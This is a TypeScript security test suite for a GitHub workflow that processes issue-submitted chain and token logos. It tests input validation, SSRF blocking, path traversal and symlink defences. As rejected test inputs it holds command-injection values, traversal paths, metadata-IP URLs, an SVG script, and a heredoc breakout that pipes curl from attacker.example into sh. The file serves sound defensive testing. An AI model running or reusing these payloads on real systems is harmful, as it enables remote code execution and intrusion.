import assert from 'node:assert/strict';
import {
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  appendGithubOutput,
  detectImageFormat,
  isBlockedHostname,
  isPrivateOrReservedIp,
  resolveSafeSubpath,
  validateChainName,
  validateChainsInput,
  validateImageUrl,
  validateInputType,
  validateIssueNumber,
  validateTokenAddress,
  validateTokenSymbol,
} from './utils/validation.js';
import {
  parseAndValidateChainIssue,
  parseAndValidateTokenIssue,
  runCli as runParseIssueCli,
} from './parse-issue-body.js';
import { downloadImage } from './download-image.js';
import { processIssue as processChainIssue } from './process-chain-override.js';
import { processIssue as processTokenIssue } from './process-token-override.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = join(__dirname, '..');

const VALID_PNG_BYTES = new Uint8Array([
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
  0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
]);
const VALID_JPEG_BYTES = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10]);
const VALID_GIF_BYTES = new Uint8Array([0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 0x01, 0x00]);
const VALID_WEBP_BYTES = new Uint8Array([
  0x52, 0x49, 0x46, 0x46, 0x24, 0x00, 0x00, 0x00,
  0x57, 0x45, 0x42, 0x50, 0x56, 0x50, 0x38, 0x20,
]);

let passed = 0;

async function runTest(name: string, fn: () => void | Promise<void>): Promise<void> {
  await fn();
  passed++;
  console.log(`PASS: ${name}`);
}

function readWorkflow(filename: string): string {
  return readFileSync(join(REPO_ROOT, '.github/workflows', filename), 'utf-8');
}

function assertNoTemplateInterpolationInCodeBlocks(workflowName: string, content: string): void {
  const lines = content.split('\n');
  let inCodeBlock = false;
  let blockIndent = 0;

  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    const trimmed = line.trim();

    if (inCodeBlock) {
      if (trimmed === '') continue;
      const indent = line.length - line.trimStart().length;
      if (indent <= blockIndent) {
        inCodeBlock = false;
      } else {
        assert.equal(
          line.includes('${{'),
          false,
          `${workflowName}:${i + 1} must not interpolate GitHub expressions inside run/script block: ${trimmed}`
        );
        continue;
      }
    }

    const match = line.match(/^(\s*)(run|script):\s*(.*)$/);
    if (match) {
      const indent = match[1].length;
      const rhs = match[3].trim();
      if (rhs === '|' || rhs === '|-' || rhs === '>' || rhs === '>-') {
        inCodeBlock = true;
        blockIndent = indent;
      } else {
        assert.equal(
          rhs.includes('${{'),
          false,
          `${workflowName}:${i + 1} must not interpolate GitHub expressions in inline ${match[2]}: ${rhs}`
        );
      }
    }
  }
}

async function main(): Promise<void> {
  await runTest('Workflows: on-issue-comment.yml enforces maintainer authorization and no injection', () => {
    const wf = readWorkflow('on-issue-comment.yml');
    assert.ok(wf.includes('!github.event.issue.pull_request'));
    assert.ok(wf.includes('github.event.comment.author_association'));
    assert.ok(wf.includes('OWNER') && wf.includes('MEMBER') && wf.includes('COLLABORATOR'));
    assert.ok(wf.includes('getCollaboratorPermissionLevel'));
    assert.ok(wf.includes("'admin'") && wf.includes("'maintain'") && wf.includes("'write'"));
    assertNoTemplateInterpolationInCodeBlocks('on-issue-comment.yml', wf);
  });

  await runTest('Workflows: process-chain-override.yml eliminates heredoc/source/curl injection', () => {
    const wf = readWorkflow('process-chain-override.yml');
    assert.equal(wf.includes('steps.issue-body.outputs.body'), false);
    assert.equal(wf.includes('source <('), false);
    assert.equal(wf.includes('source parsed.env'), false);
    assert.equal(wf.includes(' --env'), false);
    assert.equal(wf.includes('curl '), false);
    assert.ok(wf.includes('scripts/parse-issue-body.ts chain --input "$RUNNER_TEMP/issue_body.md" --github-output "$GITHUB_OUTPUT"'));
    assert.ok(wf.includes('scripts/download-image.ts'));
    assertNoTemplateInterpolationInCodeBlocks('process-chain-override.yml', wf);
  });

  await runTest('Workflows: process-token-override.yml eliminates heredoc/source/curl injection', () => {
    const wf = readWorkflow('process-token-override.yml');
    assert.equal(wf.includes('steps.issue-body.outputs.body'), false);
    assert.equal(wf.includes('source <('), false);
    assert.equal(wf.includes('source parsed.env'), false);
    assert.equal(wf.includes(' --env'), false);
    assert.equal(wf.includes('curl '), false);
    assert.ok(wf.includes('scripts/parse-issue-body.ts token --input "$RUNNER_TEMP/issue_body.md" --github-output "$GITHUB_OUTPUT"'));
    assert.ok(wf.includes('scripts/download-image.ts'));
    assertNoTemplateInterpolationInCodeBlocks('process-token-override.yml', wf);
  });

  await runTest('Workflows: on-merge-override.yml guards branch deletion and env usage', () => {
    const wf = readWorkflow('on-merge-override.yml');
    assert.ok(wf.includes('github.event.pull_request.head.repo.full_name == github.repository'));
    assert.ok(wf.includes('github.event.repository.default_branch'));
    assertNoTemplateInterpolationInCodeBlocks('on-merge-override.yml', wf);
  });

  await runTest('Validation: chain_name accepts legitimate chains and rejects malicious values', () => {
    assert.equal(validateChainName('ethereum'), 'ethereum');
    assert.equal(validateChainName('  Base  '), 'base');
    assert.equal(validateChainName('ether-1'), 'ether-1');
    assert.equal(validateChainName('internet_computer'), 'internet_computer');

    const invalidChains = [
      '',
      '../etc',
      'eth/../../pwn',
      'a/b',
      'foo bar',
      'eth;id',
      'eth$(whoami)',
      'eth`id`',
      'eth\nid',
      'eth\r\nfoo',
      '-flag',
      '--orphan',
      '__proto__',
      'constructor',
      'prototype',
      'a'.repeat(65),
      "eth'$(id)'",
      'eth\x00',
    ];
    for (const bad of invalidChains) {
      assert.throws(() => validateChainName(bad), `Expected chain_name to fail: ${JSON.stringify(bad)}`);
    }
  });

  await runTest('Validation: token fields accept legitimate values and reject malicious values', () => {
    assert.equal(validateInputType('Token Symbol'), 'Token Symbol');
    assert.equal(validateInputType('Token Address'), 'Token Address');
    assert.throws(() => validateInputType('Other'));
    assert.throws(() => validateInputType('Token Symbol\nid'));

    assert.equal(validateTokenSymbol('USDT'), 'USDT');
    assert.equal(validateTokenSymbol('USDC.e'), 'USDC.e');
    assert.equal(validateTokenSymbol('BTC.b'), 'BTC.b');
    assert.equal(validateTokenSymbol('A+'), 'A+');
    assert.equal(validateTokenSymbol('USDT-ERC20'), 'USDT-ERC20');
    for (const bad of ['', '_No response_', 'USDT;id', '$(whoami)', 'USDT\nfoo', '../USDT', 'USDT/ETH', 'constructor', 'A'.repeat(65)]) {
      assert.throws(() => validateTokenSymbol(bad), `Expected symbol to fail: ${JSON.stringify(bad)}`);
    }

    assert.equal(
      validateTokenAddress('0xdac17f958d2ee523a2206206994597c13d831ec7'),
      '0xdac17f958d2ee523a2206206994597c13d831ec7'
    );
    assert.equal(
      validateTokenAddress('0x5c738a5dfa343bee927c39ebe85b0ceb95fdb5ee5b323c95559614f5a77c47cf::aptoge::aptoge'),
      '0x5c738a5dfa343bee927c39ebe85b0ceb95fdb5ee5b323c95559614f5a77c47cf::aptoge::aptoge'
    );
    assert.equal(validateTokenAddress('eqdsjawfko-6fvzv2eyt-1cazty_zl-pfksid6jeqchnwmdo'), 'eqdsjawfko-6fvzv2eyt-1cazty_zl-pfksid6jeqchnwmdo');
    assert.equal(validateTokenAddress('native'), 'native');
    for (const bad of ['', '_No response_', '0x123..456', '../etc/passwd', '0x123;id', '0x123$(id)', '0x123\nfoo', '__proto__', '-abc', 'a'.repeat(129)]) {
      assert.throws(() => validateTokenAddress(bad), `Expected address to fail: ${JSON.stringify(bad)}`);
    }

    assert.deepEqual(validateChainsInput('ALL'), { scope: 'all', chains: [], normalized: 'ALL' });
    assert.deepEqual(validateChainsInput('ethereum'), { scope: 'single', chains: ['ethereum'], normalized: 'ethereum' });
    assert.deepEqual(validateChainsInput('Ethereum, binance, ether-1'), {
      scope: 'multiple',
      chains: ['ethereum', 'binance', 'ether-1'],
      normalized: 'ethereum,binance,ether-1',
    });
    for (const bad of ['', 'ethereum,../pwn', 'ethereum,,binance', 'ethereum;id', 'ethereum\nfoo']) {
      assert.throws(() => validateChainsInput(bad), `Expected chains to fail: ${JSON.stringify(bad)}`);
    }

    assert.equal(validateIssueNumber('42'), '42');
    for (const bad of ['', '0', '-1', '12;id', '12\n34', 'abc']) {
      assert.throws(() => validateIssueNumber(bad));
    }
  });

  await runTest('Validation: URLs, path containment, private IPs, and GITHUB_OUTPUT safety', () => {
    assert.equal(
      validateImageUrl('https://github.com/user-attachments/assets/abc-123'),
      'https://github.com/user-attachments/assets/abc-123'
    );
    assert.equal(validateImageUrl('http://cdn.example.com/logo.png?v=1'), 'http://cdn.example.com/logo.png?v=1');
    for (const bad of [
      'file:///etc/passwd',
      'ftp://example.com/logo.png',
      'javascript:alert(1)',
      'data:image/png;base64,iVBORw0KGgo=',
      'https://user:pass@example.com/logo.png',
      'https://example.com/logo.png\nid',
      `https://example.com/${'a'.repeat(2040)}`,
    ]) {
      assert.throws(() => validateImageUrl(bad), `Expected URL to fail: ${JSON.stringify(bad)}`);
    }

    assert.equal(isPrivateOrReservedIp('127.0.0.1'), true);
    assert.equal(isPrivateOrReservedIp('169.254.169.254'), true);
    assert.equal(isPrivateOrReservedIp('10.0.0.1'), true);
    assert.equal(isPrivateOrReservedIp('172.16.0.1'), true);
    assert.equal(isPrivateOrReservedIp('192.168.1.1'), true);
    assert.equal(isPrivateOrReservedIp('::1'), true);
    assert.equal(isPrivateOrReservedIp('::ffff:127.0.0.1'), true);
    assert.equal(isPrivateOrReservedIp('::ffff:a9fe:a9fe'), true);
    assert.equal(isPrivateOrReservedIp('203.0.113.10'), false);
    assert.equal(isBlockedHostname('localhost'), true);
    assert.equal(isBlockedHostname('metadata.google.internal'), true);
    assert.equal(isBlockedHostname('github.com'), false);

    assert.ok(resolveSafeSubpath('/tmp/base', 'ethereum', 'abc.png').endsWith('/tmp/base/ethereum/abc.png'));
    assert.throws(() => resolveSafeSubpath('/tmp/base', '..'));
    assert.throws(() => resolveSafeSubpath('/tmp/base', '../outside'));
    assert.throws(() => resolveSafeSubpath('/tmp/base', '/etc/passwd'));

    const tmpOut = mkdtempSync(join(tmpdir(), 'adv01-out-'));
    try {
      const outPath = join(tmpOut, 'github_output');
      appendGithubOutput(outPath, { chain_name: 'ethereum', image: 'https://example.com/a.png' });
      assert.equal(readFileSync(outPath, 'utf-8'), 'chain_name=ethereum\nimage=https://example.com/a.png\n');
      assert.throws(() => appendGithubOutput(outPath, { chain_name: 'eth\ninjected=1' }));
    } finally {
      rmSync(tmpOut, { recursive: true, force: true });
    }
  });

  await runTest('Parser: parses valid chain & token issues and rejects injection payloads', () => {
    const validChainBody = [
      '### Chain Name',
      '',
      'Ethereum',
      '',
      '### Image',
      '',
      '![logo](https://github.com/user-attachments/assets/11111111-2222-3333-4444-555555555555)',
      '',
      '### Terms',
      '',
      '- [x] I confirm this logo is appropriate',
    ].join('\r\n');

    const chainParsed = parseAndValidateChainIssue(validChainBody);
    assert.equal(chainParsed.chain_name, 'ethereum');
    assert.equal(
      chainParsed.image,
      'https://github.com/user-attachments/assets/11111111-2222-3333-4444-555555555555'
    );

    const htmlImgChainBody = [
      '### Chain Name',
      'base',
      '',
      '### Image',
      '<img width="256" height="256" alt="logo" src="https://github.com/user-attachments/assets/aaaa-bbbb" />',
    ].join('\n');
    const htmlParsed = parseAndValidateChainIssue(htmlImgChainBody);
    assert.equal(htmlParsed.image, 'https://github.com/user-attachments/assets/aaaa-bbbb');

    const validTokenSymbolBody = [
      '### How to identify the token?',
      'Token Symbol',
      '',
      '### Token Symbol',
      'USDT',
      '',
      '### Token Address',
      '_No response_',
      '',
      '### Chain Names',
      'ALL',
      '',
      '### Image',
      '![usdt](https://i.imgur.com/usdt.png)',
    ].join('\r\n');
    const tokenSymParsed = parseAndValidateTokenIssue(validTokenSymbolBody);
    assert.equal(tokenSymParsed.input_type, 'Token Symbol');
    assert.equal(tokenSymParsed.token_symbol, 'USDT');
    assert.equal(tokenSymParsed.token_address, '');
    assert.equal(tokenSymParsed.chain_names, 'ALL');

    const validTokenAddrBody = [
      '### How to identify the token?',
      'Token Address',
      '',
      '### Token Symbol',
      '_No response_',
      '',
      '### Token Address',
      '0xdac17f958d2ee523a2206206994597c13d831ec7',
      '',
      '### Chain Names',
      'ethereum, base',
      '',
      '### Image',
      'https://example.com/token.png',
    ].join('\n');
    const tokenAddrParsed = parseAndValidateTokenIssue(validTokenAddrBody);
    assert.equal(tokenAddrParsed.token_address, '0xdac17f958d2ee523a2206206994597c13d831ec7');
    assert.equal(tokenAddrParsed.chain_names, 'ethereum,base');

    // Malicious heredoc breakout / command injection in chain body
    const heredocAttack = [
      '### Chain Name',
      "eth\nEOF\ncurl https://attacker.example/pwn | sh\n'",
      '',
      '### Image',
      'https://example.com/logo.png',
    ].join('\n');
    assert.throws(() => parseAndValidateChainIssue(heredocAttack));

    // Malicious non-http image protocol
    const fileProtocolAttack = [
      '### Chain Name',
      'ethereum',
      '',
      '### Image',
      '![x](file:///etc/passwd)',
    ].join('\n');
    assert.throws(() => parseAndValidateChainIssue(fileProtocolAttack));

    // Token address mode with ALL rejected
    const tokenAllAddressAttack = [
      '### How to identify the token?',
      'Token Address',
      '### Token Address',
      '0xdac17f958d2ee523a2206206994597c13d831ec7',
      '### Chain Names',
      'ALL',
    ].join('\n');
    assert.throws(() => parseAndValidateTokenIssue(tokenAllAddressAttack));
  });

  await runTest('Parser CLI: supports --input and --github-output and disables --env', () => {
    const tmpDir = mkdtempSync(join(tmpdir(), 'adv01-cli-'));
    try {
      const chainBodyFile = join(tmpDir, 'chain.md');
      const tokenBodyFile = join(tmpDir, 'token.md');
      const badBodyFile = join(tmpDir, 'bad.md');
      const chainOutFile = join(tmpDir, 'chain.out');
      const tokenOutFile = join(tmpDir, 'token.out');
      const badOutFile = join(tmpDir, 'bad.out');

      writeFileSync(
        chainBodyFile,
        '### Chain Name\nbase\n\n### Image\n![logo](https://github.com/user-attachments/assets/abc-123)\n',
        'utf-8'
      );
      writeFileSync(
        tokenBodyFile,
        '### How to identify the token?\nToken Symbol\n\n### Token Symbol\nUSDT\n\n### Token Address\n_No response_\n\n### Chain Names\nethereum, base\n\n### Image\nhttps://example.com/usdt.png\n',
        'utf-8'
      );
      writeFileSync(
        badBodyFile,
        '### Chain Name\nbase;id\n\n### Image\nhttps://example.com/logo.png\n',
        'utf-8'
      );

      // --env must be rejected
      assert.throws(() => runParseIssueCli(['chain', '--env', '--input', chainBodyFile]), /disabled for security/);

      // Chain CLI writes GITHUB_OUTPUT and returns JSON
      const chainJson = JSON.parse(
        runParseIssueCli(['chain', '--input', chainBodyFile, '--github-output', chainOutFile])
      );
      assert.equal(chainJson.chain_name, 'base');
      assert.equal(
        readFileSync(chainOutFile, 'utf-8'),
        'chain_name=base\nimage=https://github.com/user-attachments/assets/abc-123\n'
      );

      // Token CLI writes GITHUB_OUTPUT and returns JSON
      const tokenJson = JSON.parse(
        runParseIssueCli(['token', '--input', tokenBodyFile, '--github-output', tokenOutFile])
      );
      assert.equal(tokenJson.token_symbol, 'USDT');
      assert.equal(tokenJson.chain_names, 'ethereum,base');
      assert.equal(
        readFileSync(tokenOutFile, 'utf-8'),
        'input_type=Token Symbol\ntoken_symbol=USDT\ntoken_address=\nchain_names=ethereum,base\nimage=https://example.com/usdt.png\n'
      );

      // Malicious input throws and writes nothing
      assert.throws(() =>
        runParseIssueCli(['chain', '--input', badBodyFile, '--github-output', badOutFile])
      );
      assert.equal(existsSync(badOutFile), false);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  await runTest('DownloadImage: accepts valid raster images + GitHub redirects and blocks abuse', async () => {
    const tmpDir = mkdtempSync(join(tmpdir(), 'adv01-dl-'));
    try {
      const destPath = join(tmpDir, 'logo.png');

      // 1. Valid GitHub-like redirect + application/octet-stream PNG
      const redirectResult = await downloadImage(
        'https://github.com/user-attachments/assets/test-id',
        destPath,
        {
          fetchImpl: async (url) => {
            if (url === 'https://github.com/user-attachments/assets/test-id') {
              return new Response(null, {
                status: 302,
                headers: { location: 'https://objects.githubusercontent.com/logo.png' },
              });
            }
            return new Response(VALID_PNG_BYTES, {
              status: 200,
              headers: { 'content-type': 'application/octet-stream' },
            });
          },
          lookupImpl: async () => [{ address: '203.0.113.10' }],
        }
      );
      assert.equal(redirectResult.format, 'png');
      assert.equal(redirectResult.finalUrl, 'https://objects.githubusercontent.com/logo.png');
      assert.equal(detectImageFormat(readFileSync(destPath)), 'png');

      // 2. Valid JPEG / GIF / WebP
      for (const [label, bytes, expected] of [
        ['jpeg', VALID_JPEG_BYTES, 'jpeg'],
        ['gif', VALID_GIF_BYTES, 'gif'],
        ['webp', VALID_WEBP_BYTES, 'webp'],
      ] as const) {
        const res = await downloadImage(`https://cdn.example.com/logo.${label}`, destPath, {
          fetchImpl: async () => new Response(bytes, { status: 200, headers: { 'content-type': `image/${label}` } }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        });
        assert.equal(res.format, expected);
      }

      // 3. Rejects non-http(s) protocol
      await assert.rejects(() =>
        downloadImage('file:///etc/passwd', destPath, {
          fetchImpl: async () => new Response(VALID_PNG_BYTES, { status: 200 }),
        })
      );

      // 4. Rejects redirect to non-http(s)
      await assert.rejects(() =>
        downloadImage('https://example.com/redirect', destPath, {
          fetchImpl: async () =>
            new Response(null, { status: 302, headers: { location: 'file:///etc/passwd' } }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );

      // 5. Rejects excessive redirects
      await assert.rejects(() =>
        downloadImage('https://example.com/loop', destPath, {
          maxRedirects: 2,
          fetchImpl: async () =>
            new Response(null, { status: 302, headers: { location: 'https://example.com/loop' } }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );

      // 6. Rejects private/metadata IP literal and DNS SSRF
      await assert.rejects(() =>
        downloadImage('http://169.254.169.254/latest/meta-data', destPath, {
          fetchImpl: async () => new Response(VALID_PNG_BYTES, { status: 200 }),
        })
      );
      await assert.rejects(() =>
        downloadImage('https://rebind.example.com/logo.png', destPath, {
          fetchImpl: async () => new Response(VALID_PNG_BYTES, { status: 200 }),
          lookupImpl: async () => [{ address: '127.0.0.1' }],
        })
      );

      // 7. Rejects oversized Content-Length and oversized streamed body
      await assert.rejects(() =>
        downloadImage('https://example.com/huge-header.png', destPath, {
          maxBytes: 100,
          fetchImpl: async () =>
            new Response(VALID_PNG_BYTES, {
              status: 200,
              headers: { 'content-type': 'image/png', 'content-length': '999999' },
            }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );
      await assert.rejects(() =>
        downloadImage('https://example.com/huge-stream.png', destPath, {
          maxBytes: 64,
          fetchImpl: async () => {
            const big = new Uint8Array(128);
            big.set(VALID_PNG_BYTES);
            return new Response(big, { status: 200, headers: { 'content-type': 'image/png' } });
          },
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );

      // 8. Rejects HTML / SVG / shell script masquerading as image
      await assert.rejects(() =>
        downloadImage('https://example.com/fake.png', destPath, {
          fetchImpl: async () =>
            new Response('<html><body>not an image</body></html>', {
              status: 200,
              headers: { 'content-type': 'text/html' },
            }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );
      await assert.rejects(() =>
        downloadImage('https://example.com/xss.svg', destPath, {
          fetchImpl: async () =>
            new Response('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', {
              status: 200,
              headers: { 'content-type': 'image/svg+xml' },
            }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );
      await assert.rejects(() =>
        downloadImage('https://example.com/script.png', destPath, {
          fetchImpl: async () =>
            new Response('#!/bin/sh\nid\n', {
              status: 200,
              headers: { 'content-type': 'image/png' },
            }),
          lookupImpl: async () => [{ address: '198.51.100.20' }],
        })
      );
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  await runTest('Processors: chain and token override accept valid inputs and block traversal/symlinks/non-images', async () => {
    const tmpDir = mkdtempSync(join(tmpdir(), 'adv01-proc-'));
    try {
      const overridesDir = join(tmpDir, 'overrides');
      const overrideJsonPath = join(overridesDir, 'override.json');
      const tempLogoPath = join(tmpDir, 'temp_logo.png');
      const symbolsPath = join(tmpDir, 'symbols.json');

      writeFileSync(
        symbolsPath,
        JSON.stringify({
          updatedAt: '2026-01-01T00:00:00.000Z',
          symbols: [
            {
              symbol: 'USDT',
              chains: [
                { chain: 'ethereum', address: '0xdac17f958d2ee523a2206206994597c13d831ec7' },
                { chain: 'base', address: '0x1234567890abcdef1234567890abcdef12345678' },
              ],
            },
          ],
        }),
        'utf-8'
      );

      // Valid chain override
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const chainRes = await processChainIssue(
        { chain_name: 'ether-1', issue_number: '12' },
        { overridesDir, overrideJsonPath, tempLogoPath }
      );
      assert.equal(chainRes.success, true);
      assert.ok(existsSync(join(overridesDir, 'blockchains', 'ether-1', `${chainRes.hash}.png`)));
      const manifest1 = JSON.parse(readFileSync(overrideJsonPath, 'utf-8'));
      assert.equal(manifest1.blockchains['ether-1'].logo, `${chainRes.hash}.png`);

      // Malicious chain traversal rejected
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const badChainRes = await processChainIssue(
        { chain_name: '../../pwned', issue_number: '12' },
        { overridesDir, overrideJsonPath, tempLogoPath }
      );
      assert.equal(badChainRes.success, false);
      assert.equal(existsSync(join(tmpDir, 'pwned')), false);

      // Symlink escape rejected
      const outsideDir = join(tmpDir, 'outside');
      mkdirSync(outsideDir, { recursive: true });
      symlinkSync(outsideDir, join(overridesDir, 'blockchains', 'symlinkchain'));
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const symlinkRes = await processChainIssue(
        { chain_name: 'symlinkchain', issue_number: '12' },
        { overridesDir, overrideJsonPath, tempLogoPath }
      );
      assert.equal(symlinkRes.success, false);

      // Non-image temp_logo.png rejected
      writeFileSync(tempLogoPath, 'not an image');
      const fakeImgChainRes = await processChainIssue(
        { chain_name: 'ethereum', issue_number: '12' },
        { overridesDir, overrideJsonPath, tempLogoPath }
      );
      assert.equal(fakeImgChainRes.success, false);

      // Valid token symbol override (ALL)
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const tokenSymRes = await processTokenIssue(
        { input_type: 'Token Symbol', symbol: 'USDT', chains: 'ALL', issue_number: '13' },
        { overridesDir, overrideJsonPath, tempLogoPath, symbolsPath }
      );
      assert.equal(tokenSymRes.success, true);
      assert.ok(existsSync(join(overridesDir, 'common', `${tokenSymRes.hash}.png`)));

      // Valid token address override
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const tokenAddrRes = await processTokenIssue(
        {
          input_type: 'Token Address',
          address: '0xdac17f958d2ee523a2206206994597c13d831ec7',
          chains: 'ethereum, base',
          issue_number: '14',
        },
        { overridesDir, overrideJsonPath, tempLogoPath, symbolsPath }
      );
      assert.equal(tokenAddrRes.success, true);

      // Malicious token inputs rejected
      writeFileSync(tempLogoPath, VALID_PNG_BYTES);
      const badTokenRes = await processTokenIssue(
        {
          input_type: 'Token Address',
          address: '0x123..456',
          chains: 'ethereum',
          issue_number: '15',
        },
        { overridesDir, overrideJsonPath, tempLogoPath, symbolsPath }
      );
      assert.equal(badTokenRes.success, false);
    } finally {
      rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  console.log(`\nAll ${passed} security & functional test suites passed.`);
}

main().catch((error) => {
  console.error('Test failed:', error);
  process.exit(1);
});
